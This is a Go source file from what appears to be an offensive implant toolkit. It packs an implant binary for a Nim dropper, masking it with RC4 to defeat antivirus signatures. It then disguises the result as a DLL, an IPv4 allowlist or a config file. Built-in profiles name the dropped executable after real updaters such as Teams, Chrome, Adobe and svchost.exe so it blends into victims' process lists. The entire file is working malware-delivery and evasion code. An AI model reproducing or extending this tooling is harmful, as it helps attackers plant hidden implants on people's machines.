// Package loaderpack encodes a built rascal binary into a disguised, RC4-masked
// payload that the native Nim loader (loader/nim/) decodes and executes.
//
// BUILD-HOST ONLY. This package is operator/kitgen-side tooling — it is imported
// by kitgen to PRODUCE loader payloads, and it must never be imported by rascal/
// or pkg/command (the on-target agent has no reason to encode its own dropper).
//
// # Threat model — read this before trusting the word "encrypt"
//
// The RC4 layer here is OBFUSCATION, not confidentiality. The key is baked into
// the loader that ships alongside the payload, so anyone who holds the loader can
// recover the plaintext. Its job is to defeat static content signatures and make
// the disguised file (slack.dll / ip4_list.txt / sync-config.json) look inert on
// disk — NOT to protect the payload against an analyst who has the loader. RC4 is
// chosen for size and zero-dependency parity with the tiny Nim loader, exactly as
// the Nim-loader blueprint specifies; do not read it as a security boundary.
//
// # Wire format
//
//	framed  = uint32be(len(payload)) || rc4(key, payload)
//	artifact = disguise-encode(framed)
//
// The 4-byte length header lets the txt disguise pad to a 4-byte (IPv4) boundary
// without the decoder guessing where the padding starts. Decode reverses it:
// disguise-decode -> read length -> slice ciphertext -> rc4(key, ct).
package loaderpack

import (
	"crypto/rc4"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"sort"
	"strconv"
	"strings"
)

// Disguise selects the on-disk camouflage for the encoded payload.
type Disguise string

const (
	// DisguiseRaw writes the framed ciphertext verbatim (e.g. dropped as a
	// plausible slack.dll / sync.dat — the bytes are opaque either way).
	DisguiseRaw Disguise = "raw"
	// DisguiseIPv4List renders the framed ciphertext as a newline-separated list
	// of dotted-quad IPv4 addresses (an "ip4_list.txt" / allowlist look-alike).
	DisguiseIPv4List Disguise = "ip4list"
	// DisguiseJSON embeds base64(framed) in a benign "sync-config.json" shape.
	DisguiseJSON Disguise = "json"
)

// rc4Crypt applies RC4 with key to data and returns the result. RC4 is its own
// inverse (stream XOR), so the same call encrypts and decrypts. Matches the Nim
// loader's rc4.nim (standard KSA+PRGA) byte-for-byte.
func rc4Crypt(key, data []byte) ([]byte, error) {
	if len(key) == 0 {
		return nil, fmt.Errorf("loaderpack: empty RC4 key")
	}
	c, err := rc4.NewCipher(key)
	if err != nil {
		return nil, fmt.Errorf("loaderpack: rc4 key: %w", err)
	}
	out := make([]byte, len(data))
	c.XORKeyStream(out, data)
	return out, nil
}

// frame prepends the 4-byte big-endian plaintext length to the ciphertext.
func frame(ct []byte) []byte {
	out := make([]byte, 4+len(ct))
	binary.BigEndian.PutUint32(out[:4], uint32(len(ct)))
	copy(out[4:], ct)
	return out
}

// Encode RC4-masks payload with key and wraps it in the chosen disguise.
func Encode(payload, key []byte, d Disguise) ([]byte, error) {
	ct, err := rc4Crypt(key, payload)
	if err != nil {
		return nil, err
	}
	framed := frame(ct)
	switch d {
	case DisguiseRaw, "":
		return framed, nil
	case DisguiseIPv4List:
		return encodeIPv4List(framed), nil
	case DisguiseJSON:
		return encodeJSON(framed), nil
	default:
		return nil, fmt.Errorf("loaderpack: unknown disguise %q", d)
	}
}

// Decode reverses Encode. It exists so Go tests can round-trip against the same
// wire format the Nim loader consumes (loader/nim/tests/tdecrypt.nim).
func Decode(artifact, key []byte, d Disguise) ([]byte, error) {
	var framed []byte
	var err error
	switch d {
	case DisguiseRaw, "":
		framed = artifact
	case DisguiseIPv4List:
		framed, err = decodeIPv4List(artifact)
	case DisguiseJSON:
		framed, err = decodeJSON(artifact)
	default:
		return nil, fmt.Errorf("loaderpack: unknown disguise %q", d)
	}
	if err != nil {
		return nil, err
	}
	if len(framed) < 4 {
		return nil, fmt.Errorf("loaderpack: truncated payload (%d bytes, need >=4)", len(framed))
	}
	n := binary.BigEndian.Uint32(framed[:4])
	if int(n) > len(framed)-4 {
		return nil, fmt.Errorf("loaderpack: length header %d exceeds %d ciphertext bytes", n, len(framed)-4)
	}
	return rc4Crypt(key, framed[4:4+n])
}

// encodeIPv4List renders framed bytes as dotted-quad lines, zero-padding the last
// group to a 4-byte boundary. The length header inside `framed` makes the padding
// unambiguous on decode.
func encodeIPv4List(framed []byte) []byte {
	padded := framed
	if r := len(framed) % 4; r != 0 {
		padded = make([]byte, len(framed)+(4-r))
		copy(padded, framed)
	}
	var b strings.Builder
	for i := 0; i < len(padded); i += 4 {
		fmt.Fprintf(&b, "%d.%d.%d.%d\n", padded[i], padded[i+1], padded[i+2], padded[i+3])
	}
	return []byte(b.String())
}

func decodeIPv4List(data []byte) ([]byte, error) {
	var out []byte
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		parts := strings.Split(line, ".")
		if len(parts) != 4 {
			return nil, fmt.Errorf("loaderpack: malformed ipv4 line %q", line)
		}
		for _, p := range parts {
			v, err := strconv.Atoi(p)
			if err != nil || v < 0 || v > 255 {
				return nil, fmt.Errorf("loaderpack: bad octet %q", p)
			}
			out = append(out, byte(v))
		}
	}
	return out, nil
}

// encodeJSON embeds base64(framed) in a benign config shape. The Nim decoder
// extracts the "sync" field value; the surrounding keys are cosmetic.
func encodeJSON(framed []byte) []byte {
	b64 := base64.StdEncoding.EncodeToString(framed)
	return []byte(fmt.Sprintf(`{"version":1,"channel":"stable","sync":"%s","interval":900}`, b64))
}

func decodeJSON(data []byte) ([]byte, error) {
	v, err := extractJSONString(string(data), "sync")
	if err != nil {
		return nil, err
	}
	return base64.StdEncoding.DecodeString(v)
}

// extractJSONString pulls the string value of "<field>" from a flat JSON object.
// Intentionally minimal (no encoding/json) so it mirrors the Nim loader's tiny
// hand-rolled extractor exactly — the format is ours, not arbitrary JSON.
func extractJSONString(s, field string) (string, error) {
	needle := `"` + field + `"`
	i := strings.Index(s, needle)
	if i < 0 {
		return "", fmt.Errorf("loaderpack: field %q not found", field)
	}
	rest := s[i+len(needle):]
	c := strings.IndexByte(rest, ':')
	if c < 0 {
		return "", fmt.Errorf("loaderpack: no colon after %q", field)
	}
	rest = rest[c+1:]
	q1 := strings.IndexByte(rest, '"')
	if q1 < 0 {
		return "", fmt.Errorf("loaderpack: no opening quote for %q", field)
	}
	rest = rest[q1+1:]
	q2 := strings.IndexByte(rest, '"')
	if q2 < 0 {
		return "", fmt.Errorf("loaderpack: no closing quote for %q", field)
	}
	return rest[:q2], nil
}

// Profile is a named on-disk disguise the generator ships as a default: what the
// masked payload file is called (DataName), what the loader names the dropped
// executable (ProcName), and how the payload is encoded (Disguise). These are
// the built-in disguise defaults for the loader; Teams is the default.
type Profile struct {
	Name     string
	DataName string   // disguised-payload filename on disk (e.g. teams-update.dll)
	ProcName string   // name the loader gives the dropped/executed image
	Disguise Disguise // payload encoding
}

// DefaultProfile is the disguise used when none is specified. Switched from
// "slack" to "teams" per operator request — Teams is the higher-prevalence
// enterprise binary and blends into more environments.
const DefaultProfile = "teams"

// Profiles are the generator's built-in disguise defaults. ProcName values mirror
// real updater/helper executables so the dropped image name is unremarkable in a
// process list. All ship as raw by default (the DataName carries the camouflage);
// ipv4/json are format-oriented profiles for text/JSON-only egress paths.
var Profiles = map[string]Profile{
	"teams":    {"teams", "teams-update.dll", "Update.exe", DisguiseRaw},
	"onedrive": {"onedrive", "OneDrive.Sync.dat", "OneDriveStandaloneUpdater.exe", DisguiseRaw},
	"chrome":   {"chrome", "chrome_installer.dat", "GoogleUpdate.exe", DisguiseRaw},
	"edge":     {"edge", "msedge_installer.dat", "MicrosoftEdgeUpdate.exe", DisguiseRaw},
	"slack":    {"slack", "slack.dll", "SlackUpdate.exe", DisguiseRaw},
	"zoom":     {"zoom", "zoom_update.dat", "ZoomUpdate.exe", DisguiseRaw},
	// Installer-typical disguises: these mirror the process/file names of common
	// enterprise setup + updater binaries, so a wrapped-installer drop
	// (kitgen --installer-mode wrap) blends into the software the victim expects
	// to be installing. Adobe/Java/7-Zip cover interactive installers; firewall
	// and VPN cover security-agent updaters that legitimately spawn helpers.
	"adobe":    {"adobe", "AdobeARM.dat", "AdobeARM.exe", DisguiseRaw},
	"java":     {"java", "jre_setup.dat", "jusched.exe", DisguiseRaw},
	"sevenzip": {"sevenzip", "7z_setup.dat", "7zG.exe", DisguiseRaw},
	"firewall": {"firewall", "fw_agent_update.dat", "FirewallAgentUpdate.exe", DisguiseRaw},
	"vpn":      {"vpn", "vpn_client_setup.dat", "vpnui.exe", DisguiseRaw},
	"ipv4":     {"ipv4", "ip4_list.txt", "svchost.exe", DisguiseIPv4List},
	"json":     {"json", "sync-config.json", "svchost.exe", DisguiseJSON},
}

// ProfileNames returns the built-in profile names in a stable order (for help
// text / CLI enumeration), default first.
func ProfileNames() []string {
	names := []string{DefaultProfile}
	for n := range Profiles {
		if n != DefaultProfile {
			names = append(names, n)
		}
	}
	sort.Strings(names[1:])
	return names
}

// Lookup returns a built-in profile by name, or the default profile if name is
// empty, and reports whether the name was known.
func Lookup(name string) (Profile, bool) {
	if name == "" {
		name = DefaultProfile
	}
	p, ok := Profiles[name]
	return p, ok
}

// Filename returns the conventional on-disk name for a disguise, so kitgen and
// the docs stay consistent about what a given artifact masquerades as. It follows
// the default (Teams) profile for raw payloads.
func Filename(d Disguise) string {
	switch d {
	case DisguiseIPv4List:
		return Profiles["ipv4"].DataName
	case DisguiseJSON:
		return Profiles["json"].DataName
	default:
		return Profiles[DefaultProfile].DataName
	}
}
